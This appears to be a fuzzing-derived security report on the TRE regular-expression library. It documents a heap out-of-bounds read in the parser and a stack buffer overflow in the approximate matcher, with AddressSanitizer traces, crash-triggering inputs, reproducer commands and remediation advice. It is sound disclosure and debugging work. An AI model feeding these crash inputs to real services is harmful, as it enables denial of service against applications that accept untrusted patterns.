# tre

**Reproduced from**: fuzz harness / build script / seed corpus in this directory
**Weakness class**: CWE-121, CWE-125
**Upstream report**: [#153](https://github.com/laurikari/tre/issues/153), [#154](https://github.com/laurikari/tre/issues/154)
**Evidence type**: ASAN

---


## Finding 1: Heap-buffer-overflow read in tre_parse() at lib/tre-parse.c:1224 on a length-delimited pattern

- **Severity**: high
- **CWE**: CWE-125
- **Sanitizer**: AddressSanitizer
- **Location**: `lib/tre-parse.c:1224 in tre_parse (reached from lib/tre-compile.c:1890 in tre_compile and lib/regcomp.c:121 in tre_regncompb)`

**Root cause.** tre_parse() and its helpers operate on a length-delimited pattern (ctx->re_end), but several lookahead paths dereference bytes before checking the bound. The reported 6-byte input (01 01 00 00 10 28; length-delimited pattern bytes \0\0\0() reaches the unguarded lookahead in tre_parse() at lib/tre-parse.c:1224 and triggers an AddressSanitizer heap-buffer-overflow READ of size 4. Related unguarded sites include the *(ptr + 1) / *(ptr + 2) probes in tre_parse_bracket_items(), the \) and (?...) checks in tre_parse(), the \x{...} scan, tre_parse_bound() (where tre_parse_int() can leave r at re_end before switch (*r) and while (*r == L' ')), and parse_literal in REG_LITERAL mode.

**Impact.** A crafted length-delimited pattern causes an out-of-bounds read in the parser; on ASan-instrumented builds this aborts the process (denial of service). The bounds-check fix makes the 6-byte input exit 0.

**Remediation.** Check the bound before dereferencing every lookahead. Where the lookahead is a two- or three-byte probe, test ptr + n < re_end first; where the cursor may already be at the end (tre_parse_bound(), parse_literal in REG_LITERAL mode), return the existing error or take the empty-atom path instead of reading.

**Exploitation.** Attack surface: any caller that compiles a length-delimited pattern with tre_regncompb() or tre_regcomp() on untrusted input. The 6-byte input in trigger_paths reproduces the out-of-bounds read; in the observed ASan build the impact is a sanitizer abort / denial of service rather than a write primitive.

**Reproduction.**

- **Trigger**: Reported 6-byte input (pattern bytes \0\0\0(): 01 01 00 00 10 28
- PoC file: `poc153.bin`
- Exit code: `non-zero (sanitizer abort)`

```
=================================================================
==368237==ERROR: AddressSanitizer: heap-buffer-overflow on address 0x602000000040 at pc 0x5632e4cc8226 bp 0x7ffe91ba8250 sp 0x7ffe91ba8248
READ of size 4 at 0x602000000040 thread T0
    #0 0x5632e4cc8225 in tre_parse /src/tre/lib/tre-parse.c:1224:8
    #1 0x5632e4c9e534 in tre_compile /src/tre/lib/tre-compile.c:1890:13
    #2 0x5632e4c9ab13 in tre_regncompb /src/tre/lib/regcomp.c:121:9
    #3 0x5632e4c9a142 in LLVMFuzzerTestOneInput /src/tre/tre_harness.c:26:14
    #4 0x5632e4c9a4ce in main /src/tre/tre_main.c:13:5
    #5 0x7ff18ce71d8f in __libc_start_call_main csu/../sysdeps/nptl/libc_start_call_main.h:58:16
    #6 0x7ff18ce71e3f in __libc_start_main csu/../csu/libc-start.c:392:3
    #7 0x5632e4bdc424 in _start (/src/tre/repro+0x36424) (BuildId: f758d8e781f59599915f480a3151783cf1b12570)

0x602000000040 is located 0 bytes to the right of 16-byte region [0x602000000030,0x602000000040)
allocated by thread T0 here:
    #0 0x5632e4c5f26e in __interceptor_malloc (/src/tre/repro+0xb926e) (BuildId: f758d8e781f59599915f480a3151783cf1b12570)
    #1 0x5632e4c9aa26 in tre_regncompb /src/tre/lib/regcomp.c:114:12
    #2 0x5632e4c9a4ce in main /src/tre/tre_main.c:13:5
    #3 0x7ff18ce71d8f in __libc_start_call_main csu/../sysdeps/nptl/libc_start_call_main.h:58:16

SUMMARY: AddressSanitizer: heap-buffer-overflow /src/tre/lib/tre-parse.c:1224:8 in tre_parse
Shadow bytes around the buggy address:
  0x0c047fff7fb0: 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
  0x0c047fff7fc0: 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
  0x0c047fff7fd0: 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
  0x0c047fff7fe0: 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
  0x0c047fff7ff0: 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
=>0x0c047fff8000: fa fa 06 fa fa fa 00 00[fa]fa 00 00 fa fa fa fa
  0x0c047fff8010: fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa
  0x0c047fff8020: fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa
  0x0c047fff8030: fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa
  0x0c047fff8040: fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa
  0x0c047fff8050: fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa fa
Shadow byte legend (one shadow byte represents 8 application bytes):
  Addressable:           00
  Partially addressable: 01 02 03 04 05 06 07 
  Heap left redzone:       fa
  Freed heap region:       fd
  Stack left redzone:      f1
  Stack mid redzone:       f2
  Stack right redzone:     f3
  Stack after return:      f5
  Stack use after scope:   f8
  Global redzone:          f9
  Global init order:       f6
  Poisoned by user:        f7
  Container overflow:      fc
  Array cookie:            ac
  Intra object redzone:    bb
  ASan internal:           fe
  Left alloca redzone:     ca
  Right alloca redzone:    cb
==368237==ABORTING
```

**Reproducer command.**

```bash
printf '%s' '010100001028' | xxd -r -p > poc.bin
./repro poc.bin
```

---

## Finding 2: Stack-buffer-overflow write in tre_tnfa_run_approx() from the fixed 512-entry delete-handling deque

- **Severity**: high
- **CWE**: CWE-121
- **Sanitizer**: AddressSanitizer
- **Location**: `lib/tre-match-approx.c:488 in tre_tnfa_run_approx (600-way alternation); lib/tre-match-approx.c:622 assertion on the 40-byte input`

**Root cause.** tre_tnfa_run_approx() keeps the deque of states still to process in a fixed 512-pointer stack array (tre_tnfa_approx_reach_t *ringbuffer[512]). The initial fill enqueues every state reached at the current position without checking the bound, so a TNFA with more than 512 states at one position writes past the array; the propagation loop wraps the ring but only asserts that it is not full, so with NDEBUG a full ring overwrites live entries. A 600-way a|a|...|a alternation (1201-byte input) triggers an ASan stack-buffer-overflow WRITE of size 8 at lib/tre-match-approx.c:488; the original 40-byte input from the report instead trips assert(deque_end != deque_start) at lib/tre-match-approx.c:622 through the same fixed-deque design.

**Impact.** A crafted regular-expression pattern can overflow the fixed 512-entry stack buffer in the approximate matcher (stack-buffer-overflow write) and abort the process; the 40-byte trigger hits a reachable assertion in the same deque. The fix moves the deque to the heap and doubles it, so both triggers exit 0.

**Remediation.** Count the live deque entries and move the deque to the heap, doubling its size, when it would otherwise fill. Keep the stack array for small queues; linearise the ring on growth to preserve queue order, and free the heap ring at the end of the block and on allocation failure.

**Exploitation.** Attack surface: applications that run approximate regular-expression matching (tre_reganexec / tre_regexec with approximate parameters) on untrusted patterns or subjects. The 1201-byte alternation triggers the stack-buffer-overflow write and the 40-byte input triggers the assertion; in sanitizer/assert-enabled builds this is a deterministic crash / denial of service.

**Reproduction.**

Trigger path 1: Primary trigger: 600-way alternation (1201 bytes) with more than 512 states reached at one position
- PoC file: `poc154b.bin`
- Exit code: `non-zero (sanitizer abort)`

```
=================================================================
==369007==ERROR: AddressSanitizer: stack-buffer-overflow on address 0x7ffef1c0a460 at pc 0x5557a701013e bp 0x7ffef1c09370 sp 0x7ffef1c09368
WRITE of size 8 at 0x7ffef1c0a460 thread T0
    #0 0x5557a701013d in tre_tnfa_run_approx /src/tre/lib/tre-match-approx.c:488:17
    #1 0x5557a6ff6b02 in tre_match_approx /src/tre/lib/regexec.c:314:12
    #2 0x5557a6ff67dc in tre_reganexec /src/tre/lib/regexec.c:332:10
    #3 0x5557a6ff41ea in LLVMFuzzerTestOneInput /src/tre/tre_harness.c:45:9
    #4 0x5557a6ff44ce in main /src/tre/tre_main.c:13:5
    #5 0x7f2d01933d8f in __libc_start_call_main csu/../sysdeps/nptl/libc_start_call_main.h:58:16
    #6 0x7f2d01933e3f in __libc_start_main csu/../csu/libc-start.c:392:3
    #7 0x5557a6f36424 in _start (/src/tre/repro+0x36424) (BuildId: 2322b3b0af3c9615579965d456957347cb7ea57d)

Address 0x7ffef1c0a460 is located in stack of thread T0 at offset 4320 in frame
    #0 0x5557a7008f5f in tre_tnfa_run_approx /src/tre/lib/tre-match-approx.c:204

  This frame has 6 object(s):
    [32, 64) 'default_params.byval'
    [96, 100) 'next_c' (line 206)
    [112, 116) 'pos_add_next' (line 209)
    [128, 136) 'mbstate' (line 213)
    [160, 180) 'match_costs' (line 234)
    [224, 4320) 'ringbuffer' (line 478) <== Memory access at offset 4320 overflows this variable
HINT: this may be a false positive if your program uses some custom stack unwind mechanism, swapcontext or vfork
      (longjmp and C++ exceptions *are* supported)
SUMMARY: AddressSanitizer: stack-buffer-overflow /src/tre/lib/tre-match-approx.c:488:17 in tre_tnfa_run_approx
Shadow bytes around the buggy address:
  0x10005e379430: 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
  0x10005e379440: 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
  0x10005e379450: 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
  0x10005e379460: 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
  0x10005e379470: 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
=>0x10005e379480: 00 00 00 00 00 00 00 00 00 00 00 00[f3]f3 f3 f3
  0x10005e379490: f3 f3 f3 f3 f3 f3 f3 f3 f3 f3 f3 f3 00 00 00 00
  0x10005e3794a0: 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
  0x10005e3794b0: 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
  0x10005e3794c0: 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
  0x10005e3794d0: 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00 00
Shadow byte legend (one shadow byte represents 8 application bytes):
  Addressable:           00
  Partially addressable: 01 02 03 04 05 06 07 
  Heap left redzone:       fa
  Freed heap region:       fd
  Stack left redzone:      f1
  Stack mid redzone:       f2
  Stack right redzone:     f3
  Stack after return:      f5
  Stack use after scope:   f8
  Global redzone:          f9
  Global init order:       f6
  Poisoned by user:        f7
  Container overflow:      fc
  Array cookie:            ac
  Intra object redzone:    bb
  ASan internal:           fe
  Left alloca redzone:     ca
  Right alloca redzone:    cb
==369007==ABORTING
```


Trigger path 2: Secondary trigger: 40-byte input from the report reaches assert(deque_end != deque_start) at tre-match-approx.c:622
- PoC file: `poc154.bin`
- Exit code: `non-zero (SIGABRT assertion)`

```
repro: lib/tre-match-approx.c:622: reg_errcode_t tre_tnfa_run_approx(const tre_tnfa_t *, const void *, ssize_t, tre_str_type_t, int *, regamatch_t *, regaparams_t, int, int *): Assertion `deque_end != deque_start' failed.
```

**Reproducer command.**

```bash
./repro poc154b.bin
./repro poc154.bin
```

---
